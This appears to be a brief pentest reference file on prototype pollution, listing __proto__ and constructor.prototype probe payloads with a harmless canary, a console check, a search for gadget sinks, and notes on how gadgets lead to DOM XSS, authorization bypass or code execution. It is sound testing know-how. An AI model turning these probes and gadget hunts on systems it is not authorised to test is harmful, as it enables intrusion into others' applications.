# prototype-pollution — Reference: vectors, canary, gadgets

Load on demand. PortSwigger prototype pollution topic, CWE-1321.

## Probe vectors

```
?__proto__[ppcanary]=1
?constructor[prototype][ppcanary]=1
JSON body: {"__proto__":{"ppcanary":"1"}}   (JSON.parse keeps __proto__ as own key → recursive merge pollutes)
form: __proto__.ppcanary=1
```
Canary check in page console: `({}).ppcanary` → `"1"` = polluted.

## Gadget patterns (search app JS corpus)

`rg -n 'isAdmin|role|admin|innerHTML|\.src|\.href|className|document\.cookie' js/` — a gadget reads a pollutable property into a dangerous sink. Classic: polluted `src`/`href`/`innerHTML` → DOM XSS; `isAdmin`/`role` → authz bypass; Node: `env`, `shell`, `NODE_OPTIONS` → RCE (policy-gated).

## Tools

headless chromium (canary eval + screenshot), Burp Repeater, rg over JS, domsink/polution scanners as support.

## Best-in-field reading

See `../RESOURCES.md` (xss).
